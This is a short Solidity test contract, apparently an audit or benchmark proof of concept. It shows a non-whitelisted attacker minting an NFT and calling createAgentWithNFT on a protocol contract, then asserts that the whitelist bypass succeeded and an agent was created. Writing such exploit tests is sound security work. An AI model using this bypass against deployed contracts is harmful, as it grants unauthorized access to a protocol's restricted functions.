// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address attacker = vm.addr(0xA11CE);
        uint256 tokenId = 1;
        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://app.crestal.network";

        // Normal admin configuration: point protocol at the NFT contract.
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist status changed");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "agent not created");
    }
}
